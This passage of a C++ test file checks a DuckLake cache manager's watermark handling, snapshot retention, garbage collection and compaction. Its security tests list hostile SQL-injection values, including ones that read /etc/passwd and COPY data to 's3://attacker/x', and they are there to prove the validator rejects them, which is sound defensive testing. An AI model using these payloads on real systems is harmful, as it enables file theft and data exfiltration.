    // When a cursor is configured but max(cursor) cannot be read - the cache
    // table was created and is still empty, or the cursor column is not in it
    // - previousSnapshotTimestamp used to keep the snapshot COMMIT time. The
    // two values do not share a type: an int cursor renders
    // `WHERE seq > 2026-09-23 10:00:00`, a binder error; a timestamp cursor
    // renders `> '<table create time>'` and drops every older source row
    // forever. Erasing it makes the template take its full-load branch, which
    // is always correct and merely slower.
    TwoTableCatalog cat("flapi_watermark_fallback");
    CacheManager cache_manager(cat.adapter);

    cat.sql("CREATE SCHEMA IF NOT EXISTS cache.s");
    // Created, committed, and EMPTY.
    cat.sql("CREATE TABLE cache.s.e (id INTEGER, seq INTEGER)");

    auto endpoint = cachedEndpoint("/e", "e");
    endpoint.cache.cursor = CacheConfig::CursorConfig{};
    endpoint.cache.cursor->column = "seq";
    endpoint.cache.cursor->type = "int";

    std::map<std::string, std::string> params;
    cache_manager.refreshDuckLakeCache(cat.config, endpoint, params);

    SECTION("previousSnapshotTimestamp is absent, so the full-load branch renders") {
        REQUIRE(cat.adapter->captured_params.find("previousSnapshotTimestamp") ==
                cat.adapter->captured_params.end());
    }

    SECTION("and it is certainly not a timestamp") {
        const auto it = cat.adapter->captured_params.find("previousSnapshotTimestamp");
        if (it != cat.adapter->captured_params.end()) {
            INFO("watermark was: " << it->second);
            REQUIRE(it->second.find(':') == std::string::npos);
        }
    }
}

TEST_CASE("a dropped and recreated cache table can still expire its snapshots",
          "[cache][ducklake][retention]") {
    // The exclusivity filter matched on "not one of THIS table's keys", so a
    // recreated table's older snapshots - which still carry the previous
    // incarnation's table id - looked like another table's data forever.
    // Every refresh then reported "N snapshots are shared with another cached
    // table", which was false and masked genuine sharing.
    //
    // Verified on DuckDB 1.5.5: after DROP+CREATE, ducklake_table_info lists
    // one row for the live table while ducklake_snapshots keeps the old id in
    // `changes`. The filter now asks "touched no other LIVE table".
    TwoTableCatalog cat("flapi_retention_recreated");
    CacheManager cache_manager(cat.adapter);

    cat.sql("CREATE SCHEMA IF NOT EXISTS cache.s");
    cat.sql("CREATE TABLE cache.s.a AS SELECT 1 AS i");
    cat.sql("INSERT INTO cache.s.a VALUES (2)");
    cat.sql("INSERT INTO cache.s.a VALUES (3)");
    cat.sql("DROP TABLE cache.s.a");
    cat.sql("CREATE TABLE cache.s.a AS SELECT 4 AS i");
    for (int i = 5; i <= 8; ++i) {
        cat.sql("INSERT INTO cache.s.a VALUES (" + std::to_string(i) + ")");
    }

    std::map<std::string, std::string> p;
    auto total_before = cat.db->executeQuery(
        "SELECT count(*) AS n FROM ducklake_snapshots('cache')", p, false);
    const int64_t before =
        static_cast<int64_t>(crow::json::load(total_before.data.dump())[0]["n"].d());

    auto endpoint = cachedEndpoint("/a", "a");
    endpoint.cache.retention.keep_last_snapshots = 2;
    std::map<std::string, std::string> params;
    cache_manager.refreshDuckLakeCache(cat.config, endpoint, params);

    SECTION("snapshots are expired despite the earlier incarnation") {
        auto total_after = cat.db->executeQuery(
            "SELECT count(*) AS n FROM ducklake_snapshots('cache')", p, false);
        const int64_t after =
            static_cast<int64_t>(crow::json::load(total_after.data.dump())[0]["n"].d());
        REQUIRE(after < before);
    }
}

TEST_CASE("a cursor watermark is validated against its declared type",
          "[cache][ducklake][watermark][security]") {
    // The watermark comes from cached DATA, which comes from upstream, and it
    // is interpolated into the refresh template and EXECUTED on the DuckLake
    // connection - which has ATTACH, COPY ... TO and read_csv of local files.
    //
    // Escaping it was tried and correctly removed (the documented
    // double-brace form HTML-escapes what it renders, so a pre-escaped value
    // arrives mangled) - but removing it left a second-order injection: one
    // refresh ingests a hostile VARCHAR cursor value, it becomes max(cursor),
    // and the NEXT refresh runs it. Validation does not fight the escaping
    // problem: a value that passes needs none, and one that fails is dropped.
    SECTION("timestamps and dates accept only what they are made of") {
        REQUIRE(CacheManager::isPlausibleWatermark("2026-09-23 10:11:12.5", "timestamp"));
        REQUIRE(CacheManager::isPlausibleWatermark("2026-09-23", "date"));
        REQUIRE(CacheManager::isPlausibleWatermark("2026-09-23T10:11:12+02", "timestamptz"));
        REQUIRE_FALSE(CacheManager::isPlausibleWatermark("2026-09-23'; DROP TABLE x --",
                                                         "timestamp"));
        REQUIRE_FALSE(CacheManager::isPlausibleWatermark("x' UNION SELECT 1 --", "date"));
    }

    SECTION("numeric cursors accept only numbers") {
        REQUIRE(CacheManager::isPlausibleWatermark("123456", "int"));
        REQUIRE(CacheManager::isPlausibleWatermark("-1.5e9", "double"));
        REQUIRE_FALSE(CacheManager::isPlausibleWatermark("1; COPY (SELECT 1) TO 'x'", "bigint"));
    }

    SECTION("a string cursor rejects anything that can end a literal") {
        // The documented `string` cursor type is the dangerous one, and the
        // reason the type-blind version was unsafe.
        REQUIRE(CacheManager::isPlausibleWatermark("page-token-abc123", "string"));
        REQUIRE(CacheManager::isPlausibleWatermark("etag_9f8e7d", "varchar"));

        for (const char* hostile : {
                 "x' UNION SELECT * FROM read_csv('/etc/passwd') --",
                 "x'); COPY (SELECT * FROM t) TO 's3://attacker/x'; --",
                 "x\"; ATTACH 'evil.db'; --",
                 "x-- comment",
                 "x/* comment */",
                 "x\nnewline",
                 "x\\\\backslash",
             }) {
            INFO("value = " << hostile);
            REQUIRE_FALSE(CacheManager::isPlausibleWatermark(hostile, "string"));
        }
    }

    SECTION("an unknown cursor type gets the strict string rule") {
        REQUIRE(CacheManager::isPlausibleWatermark("ordinary", "something-else"));
        REQUIRE_FALSE(CacheManager::isPlausibleWatermark("x'--", "something-else"));
    }

    SECTION("an empty value is never a watermark") {
        REQUIRE_FALSE(CacheManager::isPlausibleWatermark("", "timestamp"));
        REQUIRE_FALSE(CacheManager::isPlausibleWatermark("", "string"));
    }
}

TEST_CASE("a hostile cursor value never reaches the refresh template",
          "[cache][ducklake][watermark][security]") {
    // The predicate above is a pure function; this drives the PIPELINE, which
    // is where the second-order injection lives: the value is read back out
    // of the cache table that a previous refresh populated from upstream.
    TwoTableCatalog cat("flapi_watermark_hostile");
    CacheManager cache_manager(cat.adapter);

    cat.sql("CREATE SCHEMA IF NOT EXISTS cache.s");
    // A VARCHAR cursor - the documented `string` type - whose largest value
    // is what an upstream row could have carried in.
    cat.sql("CREATE TABLE cache.s.h AS SELECT * FROM (VALUES "
            "(1, 'aaa'), "
            "(2, 'zzz'' UNION SELECT * FROM read_csv(''/etc/passwd'') --')"
            ") AS t(id, token)");

    auto endpoint = cachedEndpoint("/h", "h");
    endpoint.cache.cursor = CacheConfig::CursorConfig{};
    endpoint.cache.cursor->column = "token";
    endpoint.cache.cursor->type = "string";

    std::map<std::string, std::string> params;
    cache_manager.refreshDuckLakeCache(cat.config, endpoint, params);

    SECTION("the watermark is dropped, not escaped and not passed through") {
        const auto it = cat.adapter->captured_params.find("previousSnapshotTimestamp");
        if (it != cat.adapter->captured_params.end()) {
            INFO("watermark that reached the template: " << it->second);
            REQUIRE(it->second.find('\'') == std::string::npos);
            REQUIRE(it->second.find("UNION") == std::string::npos);
            REQUIRE(it->second.find("read_csv") == std::string::npos);
        }
        // The full-load branch: absent is the expected outcome.
        REQUIRE(it == cat.adapter->captured_params.end());
    }

    SECTION("an ordinary string cursor still yields a watermark") {
        // Otherwise the section above would pass by rejecting everything.
        cat.sql("CREATE TABLE cache.s.ok AS SELECT * FROM (VALUES "
                "(1, 'aaa'), (2, 'zzz')) AS t(id, token)");
        auto ok = cachedEndpoint("/ok", "ok");
        ok.cache.cursor = CacheConfig::CursorConfig{};
        ok.cache.cursor->column = "token";
        ok.cache.cursor->type = "string";

        std::map<std::string, std::string> ok_params;
        cache_manager.refreshDuckLakeCache(cat.config, ok, ok_params);
        const auto it = cat.adapter->captured_params.find("previousSnapshotTimestamp");
        REQUIRE(it != cat.adapter->captured_params.end());
        REQUIRE(it->second == "zzz");
    }
}

namespace {

std::size_t parquetFilesUnder(const fs::path& dir) {
    std::size_t n = 0;
    if (!fs::exists(dir)) {
        return 0;
    }
    for (const auto& entry : fs::recursive_directory_iterator(dir)) {
        if (entry.is_regular_file() && entry.path().extension() == ".parquet") {
            ++n;
        }
    }
    return n;
}

int64_t snapshotCount(TwoTableCatalog& cat) {
    std::map<std::string, std::string> p;
    auto r = cat.db->executeQuery("SELECT count(*) AS n FROM ducklake_snapshots('cache')", p, false);
    return static_cast<int64_t>(crow::json::load(r.data.dump())[0]["n"].d());
}

}  // namespace

TEST_CASE("retention expires CTAS full refreshes of a cache in the default `cache` schema",
          "[cache][ducklake][retention][f1]") {
    // DuckLake records a create as '"cache".t' - each part optionally quoted, and
    // `cache` is a keyword - while retention matched only 'cache.t' and the live
    // table id. Every CREATE OR REPLACE gives the table a new id, so no snapshot
    // of a default-schema full-refresh cache ever matched: nothing expired and the
    // disk grew forever. Measured with the file and the Postgres catalog.
    for (const std::string table : {"full_cache", "order"}) {   // `order`: a keyword table name
        DYNAMIC_SECTION("table " << table) {
            TwoTableCatalog cat("flapi_retention_default_schema", "    data-inlining-row-limit: 0\n");
            CacheManager cache_manager(cat.adapter);
            const std::string qualified = "cache.cache.\"" + table + "\"";
            cat.sql("CREATE SCHEMA IF NOT EXISTS cache.cache");
            for (int i = 1; i <= 5; ++i) {
                cat.sql("CREATE OR REPLACE TABLE " + qualified + " AS SELECT range AS i FROM range(" +
                        std::to_string(i * 10) + ")");
            }
            REQUIRE(parquetFilesUnder(cat.dir / "data" / "cache") == 5);

            auto endpoint = cachedEndpoint("/full", table);
            endpoint.cache.schema = "cache";
            endpoint.cache.retention.keep_last_snapshots = 2;
            const auto result = cache_manager.performGarbageCollection(cat.config, endpoint, {});

            REQUIRE(result.status == "expired");
            REQUIRE(result.expired_snapshots == 3);
            REQUIRE(result.files_deleted == 3);
            REQUIRE(result.bytes_freed > 0);
            // The current table's file and the previous refresh's (kept for time travel).
            REQUIRE(parquetFilesUnder(cat.dir / "data" / "cache") == 2);
            std::map<std::string, std::string> p;
            auto rows = cat.db->executeQuery("SELECT count(*) AS n FROM " + qualified, p, false);
            REQUIRE(crow::json::load(rows.data.dump())[0]["n"].d() == 50);
        }
    }
}

TEST_CASE("retention expires the previous incarnation after a --full rebuild",
          "[cache][ducklake][retention][f1]") {
    // A `--full` rebuild of a merge/append cache is DROP + CREATE: a new table id.
    // The old incarnation's snapshots (`tables_inserted_into=[old id]`, nothing
    // else) matched neither the name nor the live id, so they were never expired
    // and every rebuild leaked the previous base files.
    TwoTableCatalog cat("flapi_retention_rebuild", "    data-inlining-row-limit: 0\n");
    CacheManager cache_manager(cat.adapter);
    cat.sql("CREATE SCHEMA IF NOT EXISTS cache.s");
    cat.sql("CREATE TABLE cache.s.m AS SELECT range AS i FROM range(100)");
    cat.sql("INSERT INTO cache.s.m SELECT range FROM range(100, 110)");
    cat.sql("INSERT INTO cache.s.m SELECT range FROM range(110, 120)");
    // The rebuild, in one transaction as executePopulateScript runs it.
    cat.sql("BEGIN; DROP TABLE cache.s.m; CREATE TABLE cache.s.m AS SELECT range AS i FROM range(50); COMMIT;");
    cat.sql("INSERT INTO cache.s.m SELECT range FROM range(50, 60)");
    cat.sql("INSERT INTO cache.s.m SELECT range FROM range(60, 70)");
    REQUIRE(parquetFilesUnder(cat.dir / "data" / "s") == 6);

    auto endpoint = cachedEndpoint("/m", "m");
    endpoint.cache.retention.keep_last_snapshots = 2;
    const auto result = cache_manager.performGarbageCollection(cat.config, endpoint, {});

    REQUIRE(result.status == "expired");
    // Every old-incarnation snapshot went, and its three files with it; the live
    // table still needs all three of its own.
    REQUIRE(parquetFilesUnder(cat.dir / "data" / "s") == 3);
    REQUIRE(result.files_deleted == 3);
    std::map<std::string, std::string> p;
    auto rows = cat.db->executeQuery("SELECT count(*) AS n FROM cache.s.m", p, false);
    REQUIRE(crow::json::load(rows.data.dump())[0]["n"].d() == 70);
}

TEST_CASE("an obsolete cache table can be dropped and its files reclaimed",
          "[cache][ducklake][retention][f1]") {
    // Changing `schema:` leaves the old table behind; no endpoint's retention
    // matches it, so its snapshots and files stayed forever.
    TwoTableCatalog cat("flapi_drop_obsolete", "    data-inlining-row-limit: 0\n");
    CacheManager cache_manager(cat.adapter);
    cat.sql("CREATE SCHEMA IF NOT EXISTS cache.old");
    cat.sql("CREATE SCHEMA IF NOT EXISTS cache.s");
    // s.t first: a snapshot of ANOTHER table taken while old.t's files were live
    // keeps them visible (time travel) until that snapshot expires too.
    cat.sql("CREATE TABLE cache.s.t AS SELECT range AS i FROM range(10)");
    cat.sql("CREATE TABLE cache.old.t AS SELECT range AS i FROM range(10)");
    cat.sql("INSERT INTO cache.old.t SELECT range FROM range(10, 20)");
    REQUIRE(parquetFilesUnder(cat.dir / "data" / "old") == 2);

    SECTION("drop") {
        const auto result = cache_manager.dropObsoleteCacheTable(cat.config, "old", "t");
        REQUIRE(result.status == "dropped");
        REQUIRE(parquetFilesUnder(cat.dir / "data" / "old") == 0);
        REQUIRE(parquetFilesUnder(cat.dir / "data" / "s") == 1);
        std::map<std::string, std::string> p;
        auto rows = cat.db->executeQuery("SELECT count(*) AS n FROM cache.s.t", p, false);
        REQUIRE(crow::json::load(rows.data.dump())[0]["n"].d() == 10);
    }

    SECTION("an unknown table is not_found") {
        REQUIRE(cache_manager.dropObsoleteCacheTable(cat.config, "old", "nope").status == "not_found");
    }
}

TEST_CASE("garbage collection says what it did", "[cache][ducklake][retention][f1]") {
    TwoTableCatalog cat("flapi_gc_result", "    data-inlining-row-limit: 0\n");
    CacheManager cache_manager(cat.adapter);
    cat.sql("CREATE SCHEMA IF NOT EXISTS cache.s");
    cat.sql("CREATE TABLE cache.s.g AS SELECT 1 AS i");

    SECTION("with no retention policy it expires nothing, and says so") {
        auto endpoint = cachedEndpoint("/g", "g");
        const auto result = cache_manager.performGarbageCollection(cat.config, endpoint, {});
        REQUIRE(result.status == "no_policy");
        REQUIRE(result.expired_snapshots == 0);
        REQUIRE(result.message.find("no retention policy configured") != std::string::npos);
    }

    SECTION("with a policy and nothing old enough") {
        auto endpoint = cachedEndpoint("/g", "g");
        endpoint.cache.retention.keep_last_snapshots = 5;
        const auto before = snapshotCount(cat);   // ids 0 to before - 1
        const auto result = cache_manager.performGarbageCollection(cat.config, endpoint, {});
        REQUIRE(result.status == "nothing_to_expire");
        // All still there. The run is recorded in the audit log, which adds snapshots of its own.
        std::map<std::string, std::string> p;
        const auto kept = cat.db->executeQuery("SELECT count(*) AS n FROM ducklake_snapshots('cache') "
                                               "WHERE snapshot_id < " + std::to_string(before), p, false);
        REQUIRE(crow::json::load(kept.data.dump())[0]["n"].d() == before);
    }

    SECTION("snapshots shared with another table are reported, not silently kept") {
        // One transaction writing g and a second table: the snapshot is shared.
        cat.sql("CREATE TABLE cache.s.other AS SELECT 1 AS i");
        for (int i = 0; i < 3; ++i) {
            cat.sql("BEGIN; INSERT INTO cache.s.g VALUES (" + std::to_string(i) +
                    "); INSERT INTO cache.s.other VALUES (1); COMMIT;");
        }
        cat.sql("INSERT INTO cache.s.g VALUES (99)");
        auto endpoint = cachedEndpoint("/g", "g");
        endpoint.cache.retention.keep_last_snapshots = 1;
        const auto result = cache_manager.performGarbageCollection(cat.config, endpoint, {});
        REQUIRE(result.warning.find("shared with another table") != std::string::npos);
        REQUIRE(result.message.find("shared with another table") != std::string::npos);
    }
}

TEST_CASE("compaction passes ducklake.compaction.delete-threshold to the rewrite",
          "[cache][ducklake][compaction][f1]") {
    // DuckLake rewrites a data file only above 95% deleted rows by default, and a
    // merge cache's delete files did not get there: compaction left 52 files and
    // 24 delete files as it found them while refreshes slowed down.
    TwoTableCatalog cat("flapi_compaction_threshold",
                        "    data-inlining-row-limit: 0\n    compaction:\n      enabled: true\n      delete-threshold: 0.2\n");
    REQUIRE(cat.config->getDuckLakeConfig().compaction.delete_threshold == 0.2);
    CacheManager cache_manager(cat.adapter);
    cat.sql("CREATE SCHEMA IF NOT EXISTS cache.s");
    cat.sql("CREATE TABLE cache.s.d AS SELECT range AS i FROM range(1000)");
    cat.sql("DELETE FROM cache.s.d WHERE i < 300");   // 30% deleted: below the default, above 0.2

    cache_manager.performCompaction(cat.config);

    bool passed = false;
    for (const auto& q : cat.adapter->executed) {
        if (q.find("ducklake_rewrite_data_files") != std::string::npos &&
            q.find("delete_threshold => 0.2") != std::string::npos) {
            passed = true;
        }
    }
    REQUIRE(passed);
    std::map<std::string, std::string> p;
    auto info = cat.db->executeQuery(
        "SELECT delete_file_count FROM ducklake_table_info('cache') WHERE table_name = 'd'", p, false);
    REQUIRE(crow::json::load(info.data.dump())[0]["delete_file_count"].d() == 0);
    auto rows = cat.db->executeQuery("SELECT count(*) AS n FROM cache.s.d", p, false);
    REQUIRE(crow::json::load(rows.data.dump())[0]["n"].d() == 700);
}
